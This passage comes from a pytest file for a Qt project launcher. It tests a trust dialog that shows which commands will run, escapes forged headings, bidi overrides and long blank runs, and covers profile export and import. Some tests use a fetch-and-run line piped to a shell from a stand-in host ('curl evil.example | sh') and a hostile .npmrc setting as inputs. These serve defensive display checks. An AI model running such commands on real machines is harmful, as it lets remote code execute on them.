    compose_files=(),
    changed=False,
) -> str:
    """The text the trust prompt would show, without opening a real modal."""
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_dialog(
            project, resolved, argv, npm_shown, port, compose_files, changed
        ),
    )
    return f"{dialog.heading.text()}\n\n{dialog.view.toPlainText()}"


def test_the_trust_dialog_shows_what_npm_will_run(qtbot, built, monkeypatch) -> None:
    """LWSM-1365. For `npm run dev` the launcher is `npm`, so the dialog's only
    sight of what runs is the scripts and `.npmrc` lines the refusal carries.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("predev", "curl evil.example | sh"), (".npmrc", "script-shell=./x.sh")),
    )

    assert "predev: curl evil.example | sh" in text
    assert ".npmrc: script-shell=./x.sh" in text


def test_the_trust_dialog_says_the_port_the_user_chose(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1628 § 4.1. The command shown is the one the yes is bound to, and it
    runs on the user's port, so the dialog says so. With no such port it says
    nothing about one."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    command = ("php", "-S", "localhost:8080")
    shown = (Path("/srv/a"), "/srv/a/index.php", command)

    plain = trust_text(window, monkeypatch, *shown)
    chosen = trust_text(window, monkeypatch, *shown, port=8123)

    assert "'localhost:8080'" in chosen
    sentence = "It will use the port you chose, 8123.\n\n"
    assert sentence in chosen
    assert chosen.replace(sentence, "") == plain


def test_the_trust_dialog_says_what_docker_is_not_checked_for(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1628 §§ 4.4 and 10: for a Compose project, and for no other."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    unchecked = "It does not check the Dockerfile, the downloaded images"
    shown = (Path("/srv/a"), "/srv/a/compose.yaml", ("docker", "compose", "up"))

    text = trust_text(
        window, monkeypatch, *shown, compose_files=("compose.yaml", ".env")
    )
    assert "/srv/a/compose.yaml" in text
    assert "these files of the project:\n.env\n" in text
    assert "building the project's Dockerfile" in text
    assert unchecked in text

    alone = trust_text(window, monkeypatch, *shown, compose_files=("compose.yaml",))
    assert unchecked in alone
    assert "these files of the project" not in alone

    script = trust_text(
        window, monkeypatch, Path("/srv/a"), "/srv/a/start.sh", ("./start.sh",)
    )
    assert "Docker" not in script


def test_an_npm_script_cannot_add_a_line_to_the_trust_prompt(
    qtbot, built, monkeypatch
) -> None:
    """The scripts come from the project's own files, so they meet the
    forgery rule the other three fields do (LWSM-1196): a line break in one is
    escaped, so it cannot draw a heading or a script line of its own.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite\npostdev: harmless"),),
    )

    assert "\npostdev: harmless" not in text
    assert text.count("postdev:") == 1, "the escaped break must stay on its line"


def test_a_lone_surrogate_in_the_trust_prompt_is_shown_not_dropped(
    qtbot, built, monkeypatch
) -> None:
    """Qt drops a lone surrogate from a string without a word (measured
    2026-10-01: `QLabel.setText("a\\ud800b")` reads back "ab"), so the prompt
    would show text that differs from what runs. A JSON `"\\ud800"` in a
    script reaches it since LWSM-1367, so it is escaped like a control
    character.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "a\ud800b"),),
    )

    assert "dev: a\\ud800b" in text


def test_a_launcher_with_no_npm_material_shows_no_npm_heading(
    qtbot, built, monkeypatch
) -> None:
    """A file launcher shows exactly what it showed before LWSM-1365."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window, monkeypatch, Path("/srv/a"), "/srv/a/start.sh", ("./start.sh",)
    )

    assert "npm" not in text


def test_a_project_name_cannot_reach_a_later_substitution(
    qtbot, built, monkeypatch
) -> None:
    """The three fields were substituted in sequence, so the first one landed
    in a template still holding `%2` and `%3` (LWSM-1181).

    A directory called `evil%2` therefore had the resolved launcher path
    pasted into its own name, in the one dialog whose entire job is saying
    what is about to run. All three go in on a single pass now, so a
    substituted value is never rescanned.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/evil%2"),
        "/srv/evil/start.sh",
        ("./start.sh",),
    )

    assert "\nevil%2\n" in text
    assert text.count("/srv/evil/start.sh") == 1


def test_an_untrusted_field_cannot_add_a_line_to_the_trust_prompt(
    qtbot, built, monkeypatch
) -> None:
    """All three fields come from a directory anybody could have created, and
    the prompt is one plain-text block whose headings are its only structure.

    A newline in a name therefore forges those headings: the box would show a
    second "This will execute:" naming a launcher other than the one about to
    run, above the real one. Line breaks are escaped, so the forged words stay
    on the line they were substituted into and cannot pass for layout.

    Asserted against a benign prompt rather than a fixed number: what is
    pinned is that an untrusted value adds no line, whatever the template
    happens to say.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    benign = trust_text(
        window, monkeypatch, Path("/srv/safe"), "/srv/safe/start.sh", ("./start.sh",)
    )
    # No `/` anywhere in it: the point is that ONE directory name forges the
    # whole structure, and a slash would make `Path` split it into components.
    forged = "safe\n\nThis will execute:\nsomething-else\n\nwith arguments:\n--ok"
    hostile = trust_text(
        window,
        monkeypatch,
        Path("/srv") / forged,
        "/srv/safe/start.sh",
        ("./start.sh",),
    )

    assert hostile.count("\n") == benign.count("\n")


def drawn_size(dialog):
    """How many lines the dialog's text is drawn on, and how wide, unwrapped.

    `trust_text` counts characters, which is what let LWSM-1196 through: a
    forged heading is a rendering, and `"\\n" in text` cannot see a break
    character it was not told to look for. This asks Qt instead.
    """
    view = dialog.view
    view.setLineWrapMode(view.LineWrapMode.NoWrap)
    dialog.show()
    QApplication.processEvents()
    size = view.document().size()
    dialog.hide()
    return size


def trust_prompt_height(window, monkeypatch, project: Path) -> float:
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_dialog(project, "/srv/safe/start.sh", ("./start.sh",)),
    )
    return drawn_size(dialog).height()


@pytest.mark.parametrize(
    "codepoint",
    [0x0A, 0x0D, 0x2028, 0x2029],
    ids=["LF", "CR", "LINE-SEPARATOR", "PARAGRAPH-SEPARATOR"],
)
def test_no_break_character_can_add_a_line_to_the_trust_prompt(
    qtbot, built, monkeypatch, codepoint
) -> None:
    """Every character the real dialog breaks on, not the two that were named.

    LWSM-1181 escaped CR and LF and its test counted `"\\n"`, so it could
    only ever see the two it already knew. Measured against a real
    `QMessageBox` on 2026-09-02, Qt also breaks on U+2028 and U+2029 — so a
    directory name carrying one still forged the second "This will execute:"
    that item shipped to prevent.

    Asserted as a height EQUALITY against a control that differs by one
    character, so the font the runner happens to use cancels out — the
    pixel-floor trap in `CLAUDE.md` is about an absolute number, and this is
    a comparison.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    # No "/" in the tail: a slash makes `Path` split the string into
    # components and the name under test collapses to the last one.
    tail = "This will execute: evil-launcher"

    # The control differs from the forgery by exactly one character, so any
    # height difference is that character's doing and nothing else.
    control = trust_prompt_height(window, monkeypatch, Path("/srv") / ("safe!" + tail))
    forged = trust_prompt_height(
        window, monkeypatch, Path("/srv") / ("safe" + chr(codepoint) + tail)
    )

    assert forged == control


@pytest.mark.parametrize(
    "codepoint",
    [0x2028, 0x2029, 0x202E, 0x0085, 0x200B],
    ids=["LINE-SEP", "PARA-SEP", "RTL-OVERRIDE", "NEL", "ZERO-WIDTH-SPACE"],
)
def test_a_layout_character_cannot_reach_the_trust_prompt(
    qtbot, built, monkeypatch, codepoint
) -> None:
    """None of them arrives as itself, whether or not Qt breaks a line on it.

    The height test beside this one sees only characters that add a LINE.
    U+202E adds none: measured on 2026-09-02, `start<U+202E>abc.sh` renders
    pixel-identically to `starths.cba`, so it forges the path in place, in the
    one dialog whose whole job is naming what is about to run. NEL and the
    zero-width space do nothing in this Qt build and are pinned anyway — the
    set was picked by category precisely because which ones bite is a property
    of the toolkit rather than of this code.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv") / ("safe" + chr(codepoint) + "tail"),
        "/srv/safe/start.sh",
        ("./start.sh",),
    )

    assert chr(codepoint) not in text


@pytest.mark.parametrize(
    "codepoint",
    [0x202E, 0x2066, 0x2067, 0x2068, 0x2069, 0x2028],
    ids=["RLO", "LRI", "RLI", "FSI", "PDI", "LINE-SEP"],
)
def test_a_bidi_control_in_an_npm_script_cannot_reach_the_trust_prompt(
    qtbot, built, monkeypatch, codepoint
) -> None:
    """LWSM-1523 point 4: the scripts and `.npmrc` lines go through the same
    escape as the three names, and the isolates U+2066..U+2069 are in the
    escaped category as the overrides are. Locked, not changed."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite" + chr(codepoint) + "x"),),
    )

    assert chr(codepoint) not in text
    assert f"dev: vite\\u{codepoint:04x}x" in text


def trust_prompt_width(window, monkeypatch, script: str) -> float:
    """How wide the real dialog lays one npm script line out."""
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_dialog(
            Path("/srv/a"), "npm", ("npm", "run", "dev"), (("dev", script),)
        ),
    )
    return drawn_size(dialog).width()


@pytest.mark.parametrize(
    "space",
    [" ", " ", " ", "　", "  "],
    ids=["SPACE", "NO-BREAK-SPACE", "EM-SPACE", "IDEOGRAPHIC-SPACE", "ALTERNATING"],
)
def test_a_long_run_of_spaces_cannot_push_an_npm_script_out_of_the_prompt(
    qtbot, built, monkeypatch, space
) -> None:
    """LWSM-1523 point 4: spaces are not a control character, so a script of
    `vite`, three thousand spaces and `&& curl evil` laid the prompt out
    thousands of pixels wide with the dangerous part off screen. A run is
    shown as its length instead.

    Asserted as a width against a control carrying the longest run left
    as typed, so the runner's font cancels out.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    tail = "&& curl evil.example | sh"

    control = trust_prompt_width(window, monkeypatch, "vite" + " " * 8 + tail)
    hostile = trust_prompt_width(window, monkeypatch, "vite" + space * 3000 + tail)
    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite" + space * 3000 + tail),),
    )

    assert hostile <= control * 1.5
    assert tail in text
    assert not re.search(r"\s{9}", text), "a run of blanks reached the prompt"


def test_every_unicode_space_separator_is_in_the_run_guard() -> None:
    """The guard names the space separators by hand, because enumerating the
    category at import costs more than the list is worth; this is the check
    that the list is the category."""
    import unicodedata

    from lwsm.mainwindow import _SPACE_SEPARATORS

    expected = {
        chr(code) for code in range(0x110000) if unicodedata.category(chr(code)) == "Zs"
    }

    assert set(_SPACE_SEPARATORS) == expected


def test_a_short_run_of_spaces_is_shown_as_typed(qtbot, built, monkeypatch) -> None:
    """The guard is for a run that lays the prompt out, not for the double
    space a real command line has."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite" + " " * 8 + "--open"),),
    )

    assert "dev: vite" + " " * 8 + "--open" in text


def disclosure_command(window, monkeypatch, cmdline: str) -> str:
    """The Command section of the disclosure box, as the box would show it."""
    from PySide6.QtWidgets import QMessageBox

    seen: dict[str, str] = {}

    def capture(box: QMessageBox) -> QMessageBox.StandardButton:
        seen["text"] = box.text()
        return QMessageBox.StandardButton.No

    monkeypatch.setattr(QMessageBox, "exec", capture)
    window._disclose_dialog(
        Path("/srv/a"), types.SimpleNamespace(pid=4242, cmdline=cmdline)
    )
    return seen["text"].split("Command:\n", 1)[1].split("\n\nStarted:", 1)[0]


def test_a_long_holder_command_line_is_bounded_with_a_visible_ellipsis(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1523 point 2: a foreign command line, up to the kernel's limit, went
    into the box unclipped, so a hostile holder could push `Continue?` and the
    buttons off screen. The bound is longer than a display name's, because the
    arguments are what the user judges the process by."""
    from lwsm.mainwindow import MAX_COMMAND_CHARS

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    shown = disclosure_command(window, monkeypatch, "node server.js " + "x" * 100_000)

    assert len(shown) == MAX_COMMAND_CHARS
    assert shown.endswith("…")
    assert shown.startswith("node server.js x")


def test_an_escaped_code_point_above_the_bmp_keeps_all_its_digits() -> None:
    """Review-code 2026-11-15 10.1: `\\u{ord:04x}` showed U+E0041 as `\\ue0041`,
    which reads as `\\ue004` then "1"."""
    from lwsm.mainwindow import _no_layout_forgery

    assert _no_layout_forgery("a\U000e0041b") == "a\\U000e0041b"
    assert _no_layout_forgery("a\u202eb") == "a\\u202eb"


def test_the_command_cut_never_lands_inside_an_escape() -> None:
    """10.1: the cut left a dangling `\\ue00` when it fell mid-escape."""
    from lwsm.mainwindow import MAX_COMMAND_CHARS, _shown_command

    for pad in range(MAX_COMMAND_CHARS - 14, MAX_COMMAND_CHARS):
        shown = _shown_command("x" * pad + "\U000e0041" * 3 + "\u202e" * 3)
        assert len(shown) <= MAX_COMMAND_CHARS
        assert shown.endswith("…")
        body = shown[:-1]
        tail = body[body.rfind("\\") :] if "\\" in body else ""
        assert tail == "" or re.fullmatch(r"\\(?:u[0-9a-f]{4}|U[0-9a-f]{8})", tail), (
            f"pad {pad}: cut inside an escape: {tail!r}"
        )


def test_an_empty_failure_message_leaves_no_blank_label(qtbot, built) -> None:
    """10.2 (LWSM-1071): `show_error("")` created and showed an empty label."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    row = rows_of(window)[0]

    row.show_error("")
    assert row._error is None, "an empty message made a label"

    row.show_error("it would not start")
    assert row._error is not None, "precondition"
    row.show_error("")
    assert row._error is None, "an empty message left the old label up"


def test_a_holder_command_line_of_ordinary_length_is_shown_whole(
    qtbot, built, monkeypatch
) -> None:
    """The shared display-name clip is 120 characters, which would cut a real
    `node` line before its last arguments. Dies on reusing it here."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    cmdline = "node /home/u/app/server.js " + " ".join(f"--opt{n}=v" for n in range(30))
    assert 200 < len(cmdline) < 400

    assert disclosure_command(window, monkeypatch, cmdline) == cmdline


def test_a_holder_command_line_cannot_add_a_line_or_a_blank_run(
    qtbot, built, monkeypatch
) -> None:
    """The escape the other fields get covers the command too, and the bound
    counts what is SHOWN: a thousand newlines are escaped to two characters
    each before the clip, not clipped as one character each."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    forged = disclosure_command(window, monkeypatch, "a\n\nContinue?\n" + "\n" * 1000)
    blanks = disclosure_command(window, monkeypatch, "a" + " " * 5000 + "b")

    assert "\n" not in forged
    assert forged.startswith("a\\n\\nContinue?\\n")
    assert blanks == "a\\s{5000}b"


def test_a_run_of_blank_looking_letters_is_shown_as_a_count(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1608 (review row 11.3). The run guard took space separators (Zs)
    only, so Hangul fillers (Lo) and the blank Braille pattern (So), which
    draw as nothing, still widened the prompt.

    Dies on a guard that knows only Zs."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    for filler in map(chr, (0x3164, 0xFFA0, 0x115F, 0x1160, 0x2800)):
        shown = disclosure_command(window, monkeypatch, "a" + filler * 50 + "b")
        assert shown == "a\\s{50}b", hex(ord(filler))


def test_an_absent_holder_command_line_reads_as_unknown(
    qtbot, built, monkeypatch
) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    assert disclosure_command(window, monkeypatch, "") == "?"


# --- LWSM-1148: exporting a profile, and merging one back in -----------------


def profile_window(
    qtbot,
    built,
    records,
    tmp_path: Path,
    *,
    to_save: str | None = None,
    to_open: str | None = None,
    load=None,
    saves: list | None = None,
    rescan: bool = True,
    save_raises: Exception | None = None,
    **seams,
) -> tuple[MainWindow, ProjectController]:
    """A window whose registry is reachable and whose file dialogs are fakes.

    Both pickers are injected in every test here for `SettingsDialog`'s reason:
    a real `QFileDialog` blocks the event loop with nobody to click it, which
    is a hang rather than a failure.
    """
    controller = build_controller(built, list(records), FakeProbe())

    def fake_save(path, merged, *, load) -> None:
        if save_raises is not None:
            raise save_raises
        if saves is not None:
            saves.append((path, list(merged), load))

    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=fake_save,
    )
    context = mainwindow.RescanContext(
        roots=(tmp_path / "roots",),
        scan=lambda _roots: scanner.ScanResult(
            projects=(), timed_out=False, unlistable_roots=()
        ),
        now=lambda: "2026-08-21T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context if rescan else None,
        projects_file=files,
        load=load if load is not None else LoadResult([], [], 0),
        choose_profile_to_save=lambda: to_save,
        choose_profile_to_open=lambda: to_open,
        **seams,
    )
    qtbot.addWidget(window)
    return window, controller


def test_the_file_menu_offers_export_and_import(qtbot, built, tmp_path) -> None:
    """Asserted as the whole list, like the Settings menu beside it, so an
    entry added without a decision about its placement lands here."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    assert entry_texts(window._file_menu) == [
        "&Rescan projects",
        "&Export profile...",
        "&Import profile...",
        "&Quit",
    ]
    assert all("&" in text for text in entry_texts(window._file_menu))


def test_the_profile_entries_are_absent_without_a_registry(qtbot, built) -> None:
    """Both or neither. Exporting needs the `LoadResult` its gate reads and
    importing needs somewhere to write back to, so a window holding neither
    gets no entry rather than one that reports a failure when chosen."""
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))

    assert window._export_action is None
    assert window._import_action is None
    assert "&Export profile..." not in entry_texts(window._file_menu)


def test_saving_needs_the_registry_file_and_not_a_rescan(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1358. Every writer saved through the Rescan context, so a window
    without Rescan could not hide a project, store a browser choice, export
    or import. Given the registry file and no rescan, all of those work and
    only Rescan is missing."""
    saves: list = []
    controller = build_controller(built, [record("a", 3000)], FakeProbe())
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        projects_file=registry.ProjectsFile(
            tmp_path / "projects.json",
            save=lambda path, records, *, load: saves.append(list(records)),
        ),
        load=LoadResult([], [], 0),
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    assert entry_texts(window._file_menu) == [
        "&Export profile...",
        "&Import profile...",
        "&Quit",
    ]
    window.set_project_hidden(controller.records()[0].path, True)
    assert saves and [r.hidden for r in saves[-1]] == [True]


def test_export_writes_a_profile_that_loads_back(qtbot, built, tmp_path) -> None:
    """End to end through the seam: the file the picker named holds exactly
    the controller's records."""
    profile = tmp_path / "saved.json"
    records = two_rows()
    window, _ = profile_window(qtbot, built, records, tmp_path, to_save=str(profile))

    window._export_action.trigger()

    assert registry.load_projects(profile).records == records
    assert str(profile) in message_of(window)


def test_a_bare_export_name_gets_the_json_suffix_the_import_filter_shows(
    qtbot, built, tmp_path
) -> None:
    """A name typed without a suffix is saved as `<name>.json`, because the
    Import dialog lists only `*.json` and would hide the file (LWSM-1569)."""
    records = two_rows()
    window, _ = profile_window(
        qtbot, built, records, tmp_path, to_save=str(tmp_path / "backup")
    )

    window._export_action.trigger()

    assert registry.load_projects(tmp_path / "backup.json").records == records


def test_an_import_that_is_interrupted_is_not_swallowed(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """`KeyboardInterrupt` is not "the import could not be applied": it
    propagates, and the `finally` still gives the controls back (LWSM-1569)."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    def interrupted(*_args, **_kwargs):
        raise KeyboardInterrupt

    monkeypatch.setattr(window, "_apply_merge", interrupted)
    window._rescan_in_flight = True

    with pytest.raises(KeyboardInterrupt):
        window._on_import_done(
            mainwindow._Imported(registry.MergeResult([], [], {}), {})
        )

    assert window._rescan_in_flight is False


def test_a_cancelled_export_writes_nothing(qtbot, built, tmp_path) -> None:
    """The picker returning None is the user pressing Cancel, and it must not
    reach the writer or the banner."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path, to_save=None)

    window._export_action.trigger()

    assert list(tmp_path.glob("*.json")) == []
    assert message_of(window) == ""


def test_an_export_refusal_reaches_the_status_bar(qtbot, built, tmp_path) -> None:
    """A refused export must SAY so. A silent one leaves the user believing
    they hold a known-good configuration they do not have."""
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_save=str(tmp_path / "saved.json"),
        load=LoadResult(records=[], reasons=["bad row"], rows_refused=1),
    )

    window._export_action.trigger()

    message = message_of(window)
    assert "Profile not saved" in message
    assert "incomplete" in message
    assert not (tmp_path / "saved.json").exists()


def test_an_export_written_but_not_made_durable_is_called_saved(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """review-code 2026-10-08 L07-M1: `RegistryNotDurable` is a
    `RegistryError`, so a profile that WAS written, with only its survival of
    a crash in doubt, was reported "Profile not saved" — and a user who
    believes that may delete the file or export again somewhere else. Worded
    as `_write_records` words the same case (known-issue-047)."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / "saved.json")
    )

    def written_not_durable(*_args, **_kwargs) -> None:
        raise registry.RegistryNotDurable("fsync of the directory failed")

    monkeypatch.setattr(registry, "export_profile", written_not_durable)

    window._export_action.trigger()

    message = message_of(window)
    assert "not saved" not in message, message
    assert "may not survive a crash" in message, message
    assert "fsync of the directory failed" in message, message


def test_a_successful_export_reaches_the_log(qtbot, built, tmp_path, caplog) -> None:
    """LWSM-1529 point 1: `design.md § Observability`, every config write."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / "saved.json")
    )

    with caplog.at_level(logging.INFO, logger="lwsm.mainwindow"):
        window._export_action.trigger()

    assert "the profile was exported" in caplog.text


def test_an_export_bug_is_logged_and_named_as_internal(
    qtbot, built, tmp_path, caplog, monkeypatch
) -> None:
    """LWSM-1529 point 2. Driven through the menu, where Qt prints and drops an
    escaping exception: nothing reached the banner or the log."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / "saved.json")
    )

    def broken(*_args, **_kwargs) -> None:
        raise TypeError("a bug, not a full disk")

    monkeypatch.setattr(registry, "export_profile", broken)

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._export_action.trigger()

    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records)
    message = message_of(window)
    assert "internal error" in message, message
    assert "a bug, not a full disk" not in message, message


def test_an_import_bug_is_logged_and_named_as_internal(
    qtbot, built, tmp_path, caplog, monkeypatch
) -> None:
    """LWSM-1529 point 2, the import side of the same slot."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(tmp_path / "in.json")
    )

    def broken(*_args, **_kwargs) -> None:
        raise TypeError("a bug, not a bad file")

    monkeypatch.setattr(registry, "load_projects", broken)

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._import_action.trigger()

    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records)
    message = message_of(window)
    assert "internal error" in message, message
    assert "a bug, not a bad file" not in message, message
    assert window._import_action.isEnabled()


def write_profile(tmp_path: Path, projects: list[dict]) -> Path:
    profile = tmp_path / "profile.json"
    profile.write_text(
        json.dumps({"schema_version": 1, "projects": projects}), encoding="utf-8"
    )
    return profile


def test_import_restores_the_user_half_saves_it_and_updates_the_controller(
    qtbot, built, tmp_path
) -> None:
    """The three things an import has to do, asserted together — a merge that
    is computed and never written is the shape LWSM-1136 shipped."""
    saves: list = []
    profile = write_profile(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile", "port_override": 9100}],
    )
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(saves) == 1, timeout=3000)

    restored = controller.records()[0]
    assert restored.name == "a-from-profile"
    assert restored.port_override == 9100
    # The detected half stays this machine's.
    assert restored.port == 5005
    assert len(saves) == 1
    assert saves[0][1] == controller.records()
    assert "Import:" in message_of(window)


def test_an_import_is_refused_when_the_profile_had_any_refusal(
    qtbot, built, tmp_path
) -> None:
    """The guarantee `user_half_applied` rests on, and the reason it needs no
    per-field qualifier.

    A field refusal keeps the row and drops the field, so a profile with one
    hand-typed `"port_override": "9100"` would otherwise restore a user half
    with a hole in it — writing `None` over a stored override, which is the
    exact defect the LWSM-1007 gate caught on the rescan merge.
    """
    saves: list = []
    profile = write_profile(
        tmp_path, [{"path": "/srv/a", "name": "a", "port_override": "9100"}]
    )
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    before = controller.records()

    window._import_action.trigger()

    assert controller.records() == before
    assert saves == []
    assert "Profile not loaded" in message_of(window)


def test_an_unreadable_profile_is_refused(qtbot, built, tmp_path) -> None:
    """`load_projects` raising is reported, never allowed to escape a menu
    trigger — PySide6 swallows what escapes a slot."""
    profile = tmp_path / "profile.json"
    profile.write_text("{not json", encoding="utf-8")
    saves: list = []
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    before = controller.records()

    window._import_action.trigger()

    assert controller.records() == before
    assert saves == []
    assert "Profile not loaded" in message_of(window)


def test_a_cancelled_import_changes_nothing(qtbot, built, tmp_path) -> None:
    saves: list = []
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=None, saves=saves
    )
    before = controller.records()

    window._import_action.trigger()

    assert controller.records() == before
    assert saves == []
    assert message_of(window) == ""


def test_import_is_disabled_while_a_rescan_is_in_flight(qtbot, built, tmp_path) -> None:
    """Not tidiness: a rescan that started first writes last, so an imported
    user half would be silently dropped by it. Export is left alone because it
    only reads.

    This drives `_set_registry_writers_enabled`, which is the one place the flight state
    reaches any control; that the rescan flow calls it is pinned by the button
    tests above.
    """
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    window._set_registry_writers_enabled(False)
    assert not window._import_action.isEnabled()
    assert window._export_action.isEnabled()

    window._set_registry_writers_enabled(True)
    assert window._import_action.isEnabled()


@pytest.mark.parametrize("with_rescan", [True, False])
def test_an_import_merges_off_the_gui_thread(
    qtbot, built, tmp_path, monkeypatch, with_rescan
) -> None:
    """LWSM-1517: the merge resolves every stored and every imported path,
    and a project on a hard-mounted share whose server is down blocks there.
    Run in the menu's slot, that froze the window. Profiles need no rescan
    context (LWSM-1358), so a window without one must still import."""
    on_gui_thread: list[bool] = []
    real = registry.merge_imported

    def recording(stored, imported):
        on_gui_thread.append(threading.current_thread() is threading.main_thread())
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", recording)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        rescan=with_rescan,
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(saves) == 1, timeout=3000)

    assert on_gui_thread == [False]
    assert controller.records()[0].name == "a-from-profile"
    assert "Import:" in message_of(window)
    assert window._import_action.isEnabled()


def test_rescan_waits_while_an_import_is_merging(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """One merge at a time, the reason Import is disabled during a rescan:
    each merge starts from the records it was handed, so whichever lands
    second would write over the other's result."""
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: not window._rescan_button.isEnabled(), timeout=3000)
        assert not window._import_action.isEnabled()
        window._rescan_action.trigger()
    finally:
        release.set()
    qtbot.waitUntil(lambda: window._import_action.isEnabled(), timeout=3000)

    assert len(saves) == 1, "a rescan ran while the import was merging"
    assert window._rescan_button.isEnabled()


def test_an_edit_saved_while_an_import_merges_survives_it(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1597: the import merges against the records as they were when it
    STARTED, and the row controls stay live meanwhile. A hide saved while it
    ran, on a row the profile does not name, and a port a poll confirmed, were
    both written back as their old values when the merge landed — after the
    status bar had said the hide was saved. What the profile restores still
    lands."""
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: not window._import_action.isEnabled(), timeout=3000)
        window.set_project_hidden(Path("/srv/b"), True)
        # What a poll does: learn the port, then save it.
        a, b = controller.records()
        controller.set_records([dataclasses.replace(a, confirmed_port=5006), b])
        window._save_confirmed_ports()
    finally:
        release.set()
    qtbot.waitUntil(lambda: window._import_action.isEnabled(), timeout=3000)

    a, b = controller.records()
    assert a.name == "a-from-profile"
    assert a.confirmed_port == 5006
    assert b.hidden
    assert saves[-1][1] == [a, b]


def test_an_import_keeps_a_field_edited_while_it_ran_and_restores_the_rest(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1597, on a row the profile names: the field the user changed
